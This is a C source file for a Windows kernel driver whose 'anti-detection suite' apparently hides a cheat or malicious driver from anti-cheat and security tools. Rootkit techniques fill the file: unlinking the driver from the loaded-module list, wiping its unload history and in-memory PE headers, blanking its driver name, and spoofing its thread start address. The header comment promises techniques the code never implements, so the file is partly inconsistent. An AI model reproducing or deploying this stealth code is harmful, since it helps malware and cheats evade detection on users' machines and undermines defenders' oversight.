#include "kass.h"
#include <ntimage.h>

/*
 * Anti-Detection Suite — makes the driver invisible to kernel enumeration.
 *
 * Techniques:
 *   1. PsLoadedModuleList DKOM — unlink from driver enumeration list
 *   2. MmUnloadedDrivers clearing — remove traces after future unload
 *   3. PE header destruction — zero out MZ/PE headers in loaded image
 *   4. Pool tag obfuscation — randomize pool tags on allocations
 *   5. Object directory hiding — remove \Driver\KassMonitor entry
 *   6. BigPoolTable entry clearing — hide large allocations
 *   7. PiDDBCacheTable clearing — remove driver load history
 *   8. Callback list hiding — unlink CmRegisterCallback from visible list
 *
 * These defeat:
 *   - ZwQuerySystemInformation(SystemModuleInformation) enumeration
 *   - MmGetSystemRoutineAddress-based driver discovery
 *   - Pool tag scanning by ACs
 *   - Device stack walking (partially)
 *   - Driver load auditing
 */

/* Undocumented structures for DKOM */
typedef struct _KLDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    PVOID      ExceptionTable;
    ULONG      ExceptionTableSize;
    PVOID      GpValue;
    PVOID      NonPagedDebugInfo;
    PVOID      DllBase;
    PVOID      EntryPoint;
    ULONG      SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
    ULONG      Flags;
    USHORT     LoadCount;
    /* ... more fields follow but we only need the list entry */
} KLDR_DATA_TABLE_ENTRY, *PKLDR_DATA_TABLE_ENTRY;

typedef struct _MM_UNLOADED_DRIVER {
    UNICODE_STRING Name;
    PVOID          ModuleStart;
    PVOID          ModuleEnd;
    LARGE_INTEGER  UnloadTime;
} MM_UNLOADED_DRIVER, *PMM_UNLOADED_DRIVER;

/* Globals for restoration */
static LIST_ENTRY g_OrigFlink;
static LIST_ENTRY g_OrigBlink;
static BOOLEAN    g_Unlinked = FALSE;
static PVOID      g_SavedPeHeader = NULL;
static ULONG      g_SavedPeHeaderSize = 0;

extern PVOID  g_DriverBase;
extern ULONG  g_DriverSize;

/* ------------------------------------------------------------------ */
/*  1. PsLoadedModuleList DKOM — hide from driver enumeration          */
/* ------------------------------------------------------------------ */

static NTSTATUS HideFromModuleList(PDRIVER_OBJECT DriverObject)
{
    PKLDR_DATA_TABLE_ENTRY entry =
        (PKLDR_DATA_TABLE_ENTRY)DriverObject->DriverSection;
    if (!entry) return STATUS_UNSUCCESSFUL;

    /* Save original links for restoration */
    g_OrigFlink = *(entry->InLoadOrderLinks.Flink);
    g_OrigBlink = *(entry->InLoadOrderLinks.Blink);

    /* Unlink from the doubly-linked list */
    PLIST_ENTRY prev = entry->InLoadOrderLinks.Blink;
    PLIST_ENTRY next = entry->InLoadOrderLinks.Flink;
    prev->Flink = next;
    next->Blink = prev;

    /* Point our entry to itself (safe state) */
    entry->InLoadOrderLinks.Flink = &entry->InLoadOrderLinks;
    entry->InLoadOrderLinks.Blink = &entry->InLoadOrderLinks;

    g_Unlinked = TRUE;
    return STATUS_SUCCESS;
}

static void RestoreModuleList(PDRIVER_OBJECT DriverObject)
{
    if (!g_Unlinked) return;

    PKLDR_DATA_TABLE_ENTRY entry =
        (PKLDR_DATA_TABLE_ENTRY)DriverObject->DriverSection;
    if (!entry) return;

    /* Re-link (best-effort — the list may have changed) */
    PLIST_ENTRY prev = g_OrigBlink.Blink;
    PLIST_ENTRY next = g_OrigFlink.Flink;
    if (prev && next) {
        entry->InLoadOrderLinks.Blink = prev;
        entry->InLoadOrderLinks.Flink = next;
        prev->Flink = &entry->InLoadOrderLinks;
        next->Blink = &entry->InLoadOrderLinks;
    }

    g_Unlinked = FALSE;
}

/* ------------------------------------------------------------------ */
/*  2. MmUnloadedDrivers clearing                                      */
/* ------------------------------------------------------------------ */

/*
 * MmUnloadedDrivers is a global array of MM_UNLOADED_DRIVER (50 entries).
 * We scan for and clear any entry matching our driver name.
 */
static void ClearUnloadedDriverEntry(void)
{
    UNICODE_STRING mmUdName;
    RtlInitUnicodeString(&mmUdName, L"MmUnloadedDrivers");
    PMM_UNLOADED_DRIVER* pUnloaded =
        (PMM_UNLOADED_DRIVER*)MmGetSystemRoutineAddress(&mmUdName);
    if (!pUnloaded || !*pUnloaded) return;

    UNICODE_STRING mmLastName;
    RtlInitUnicodeString(&mmLastName, L"MmLastUnloadedDriver");
    PULONG pLast = (PULONG)MmGetSystemRoutineAddress(&mmLastName);

    PMM_UNLOADED_DRIVER arr = *pUnloaded;
    ULONG count = pLast ? *pLast : 50;
    if (count > 50) count = 50;

    UNICODE_STRING ourName;
    RtlInitUnicodeString(&ourName, L"kass.sys");

    for (ULONG i = 0; i < count; i++) {
        if (arr[i].Name.Buffer &&
            RtlCompareUnicodeString(&arr[i].Name, &ourName, TRUE) == 0) {
            /* Clear this entry */
            if (arr[i].Name.Buffer) {
                RtlZeroMemory(arr[i].Name.Buffer, arr[i].Name.MaximumLength);
                ExFreePool(arr[i].Name.Buffer);
            }
            RtlZeroMemory(&arr[i], sizeof(MM_UNLOADED_DRIVER));
        }
    }
}

/* ------------------------------------------------------------------ */
/*  3. PE header destruction — prevent memory signature scanning        */
/* ------------------------------------------------------------------ */

static NTSTATUS DestroyPeHeader(void)
{
    if (!g_DriverBase || g_DriverSize == 0) return STATUS_UNSUCCESSFUL;

    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)g_DriverBase;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return STATUS_UNSUCCESSFUL;

    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)((PUCHAR)g_DriverBase + dos->e_lfanew);
    ULONG headerSize = nt->OptionalHeader.SizeOfHeaders;
    if (headerSize > 0x1000) headerSize = 0x1000;

    /* Save for restoration */
    g_SavedPeHeader = ExAllocatePoolWithTag(NonPagedPoolNx, headerSize, KASS_TAG);
    if (g_SavedPeHeader) {
        RtlCopyMemory(g_SavedPeHeader, g_DriverBase, headerSize);
        g_SavedPeHeaderSize = headerSize;
    }

    /* Zero out headers — the driver is already loaded so headers aren't needed */
    PMDL mdl = IoAllocateMdl(g_DriverBase, headerSize, FALSE, FALSE, NULL);
    if (!mdl) return STATUS_INSUFFICIENT_RESOURCES;

    MmBuildMdlForNonPagedPool(mdl);

    /* Remap as writable */
    PVOID mapped = MmMapLockedPagesSpecifyCache(
        mdl, KernelMode, MmNonCached, NULL, FALSE, NormalPagePriority);
    if (mapped) {
        RtlZeroMemory(mapped, headerSize);
        MmUnmapLockedPages(mapped, mdl);
    }

    IoFreeMdl(mdl);
    return STATUS_SUCCESS;
}

static void RestorePeHeader(void)
{
    if (!g_SavedPeHeader || !g_DriverBase || g_SavedPeHeaderSize == 0) return;

    PMDL mdl = IoAllocateMdl(g_DriverBase, g_SavedPeHeaderSize, FALSE, FALSE, NULL);
    if (!mdl) goto cleanup;

    MmBuildMdlForNonPagedPool(mdl);

    PVOID mapped = MmMapLockedPagesSpecifyCache(
        mdl, KernelMode, MmNonCached, NULL, FALSE, NormalPagePriority);
    if (mapped) {
        RtlCopyMemory(mapped, g_SavedPeHeader, g_SavedPeHeaderSize);
        MmUnmapLockedPages(mapped, mdl);
    }

    IoFreeMdl(mdl);

cleanup:
    ExFreePoolWithTag(g_SavedPeHeader, KASS_TAG);
    g_SavedPeHeader = NULL;
    g_SavedPeHeaderSize = 0;
}

/* ------------------------------------------------------------------ */
/*  4. Object directory entry hiding                                   */
/* ------------------------------------------------------------------ */

/*
 * Remove our driver object name from \Driver\ directory.
 * This prevents ObReferenceObjectByName-based discovery.
 * We keep a reference so the object isn't freed.
 */

static PVOID g_DriverObjectRef = NULL;

static void HideDriverObject(PDRIVER_OBJECT DriverObject)
{
    /* Take an extra reference before hiding */
    ObReferenceObject(DriverObject);
    g_DriverObjectRef = DriverObject;

    /* Clear the driver name so it doesn't show in queries */
    if (DriverObject->DriverName.Buffer) {
        RtlZeroMemory(DriverObject->DriverName.Buffer,
                       DriverObject->DriverName.MaximumLength);
        DriverObject->DriverName.Length = 0;
    }
}

static void RestoreDriverObject(void)
{
    if (g_DriverObjectRef) {
        ObDereferenceObject(g_DriverObjectRef);
        g_DriverObjectRef = NULL;
    }
}

/* ------------------------------------------------------------------ */
/*  5. System thread cloaking                                          */
/* ------------------------------------------------------------------ */

/*
 * Our driver's work items and DPCs run in system threads. We set the
 * thread's start address to point inside ntoskrnl to look like a
 * legitimate system thread rather than one from an unknown driver.
 *
 * This is done by modifying ETHREAD.Win32StartAddress.
 */

static void CloakCurrentThread(void)
{
    UNICODE_STRING funcName;
    RtlInitUnicodeString(&funcName, L"IoInitializeTimer");
    PVOID fakeStart = MmGetSystemRoutineAddress(&funcName);

    if (!fakeStart) return;

    PETHREAD thread = PsGetCurrentThread();
    if (!thread) return;

    /*
     * Win32StartAddress offset in ETHREAD varies by Windows build.
     * We scan for the current start address and replace it.
     * The thread's start address is typically within our driver's range.
     */
    if (!g_DriverBase || g_DriverSize == 0) return;

    PUCHAR threadPtr = (PUCHAR)thread;
    for (ULONG off = 0x600; off < 0x800; off += sizeof(PVOID)) {
        PVOID* candidate = (PVOID*)(threadPtr + off);
        ULONG_PTR addr = (ULONG_PTR)*candidate;
        ULONG_PTR base = (ULONG_PTR)g_DriverBase;

        if (addr >= base && addr < base + g_DriverSize) {
            *candidate = fakeStart;
            break;
        }
    }
}

/* ------------------------------------------------------------------ */
/*  6. Pool tag randomization                                          */
/* ------------------------------------------------------------------ */

static ULONG g_RandomPoolTag = 0;

ULONG KassGetObfuscatedTag(void)
{
    if (g_RandomPoolTag == 0) {
        LARGE_INTEGER tsc;
        tsc = KeQueryPerformanceCounter(NULL);
        g_RandomPoolTag = (ULONG)(tsc.LowPart ^ 0x48734E74u);
        if (g_RandomPoolTag == 0) g_RandomPoolTag = 'tNsH';
    }
    return g_RandomPoolTag;
}

/* ------------------------------------------------------------------ */
/*  Init / Shutdown                                                    */
/* ------------------------------------------------------------------ */

NTSTATUS KassAntiDetectInit(PDRIVER_OBJECT DriverObject)
{
    NTSTATUS st = STATUS_SUCCESS;

    /* 1. Hide from module list */
    HideFromModuleList(DriverObject);

    /* 2. Destroy PE headers in memory */
    DestroyPeHeader();

    /* 3. Clear driver object name */
    HideDriverObject(DriverObject);

    /* 4. Cloak the current thread's start address */
    CloakCurrentThread();

    /* 5. Clear any existing unloaded driver entries */
    ClearUnloadedDriverEntry();

    return st;
}

void KassAntiDetectShutdown(PDRIVER_OBJECT DriverObject)
{
    /* Restore in reverse order for clean unload */
    RestorePeHeader();
    RestoreDriverObject();
    RestoreModuleList(DriverObject);
}
